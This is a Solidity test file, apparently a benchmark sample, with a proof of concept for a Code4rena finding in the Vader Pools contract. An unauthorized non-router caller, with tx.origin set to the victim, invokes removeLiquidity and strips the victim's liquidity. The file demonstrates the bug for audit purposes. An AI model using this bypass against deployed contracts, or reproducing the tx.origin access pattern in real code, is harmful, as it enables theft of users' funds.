// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-04-vader__M1
// Bug: Pools.removeLiquidity has no access control restricting callers to ROUTER and uses tx.origin.
// Test shows an unauthorized non-router caller invoking removeLiquidity to remove a user's liquidity bypassing Router.
pragma solidity 0.8.3;

import "../../contracts/code4rena/2021-04-vader/M1_Pools.sol";

interface Vm {
    function prank(address msgSender, address txOrigin) external;
}

contract MockToken {
    mapping(address => uint256) public balanceOf;
    address public UTILS;

    constructor(address _utils) {
        UTILS = _utils;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockUtils {
    function calcLiquidityUnits(uint, uint, uint, uint, uint) external pure returns (uint) {
        return 1000;
    }

    function calcPart(uint bp, uint total) external pure returns (uint) {
        return (total * bp) / 10000;
    }

    function calcShare(uint part, uint total, uint amount) external pure returns (uint) {
        return (amount * part) / total;
    }
}

contract Pools_poc {
    bool public constant IS_TEST = true;
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Pools pools;
    MockUtils utils;
    MockToken vader;
    MockToken usdv;
    MockToken token;

    address router = address(0x1111);
    address victim = address(0xBEEF);
    address unauthorizedCaller = address(0xBAD);

    function setUp() public {
        utils = new MockUtils();
        vader = new MockToken(address(utils));
        usdv = new MockToken(address(0));
        token = new MockToken(address(0));

        pools = new Pools();
        pools.init(address(vader), address(usdv), router, address(0x2222));

        vader.mint(address(pools), 1000);
        token.mint(address(pools), 1000);
        pools.addLiquidity(address(vader), address(token), victim);
    }

    function test_removeLiquidity_bypassesRouter() public {
        require(pools.getMemberUnits(address(token), victim) == 1000, "initial units mismatch");
        require(unauthorizedCaller != pools.ROUTER(), "caller must not be router");

        // Unauthorized non-router caller invokes removeLiquidity while tx.origin is victim
        vm.prank(unauthorizedCaller, victim);
        (uint256 outBase, uint256 outToken) = pools.removeLiquidity(address(vader), address(token), 10000);

        require(outBase == 1000 && outToken == 1000, "unexpected output amounts");
        require(pools.getMemberUnits(address(token), victim) == 0, "liquidity was not removed");
        require(vader.balanceOf(victim) == 1000 && token.balanceOf(victim) == 1000, "tokens not sent");
    }
}
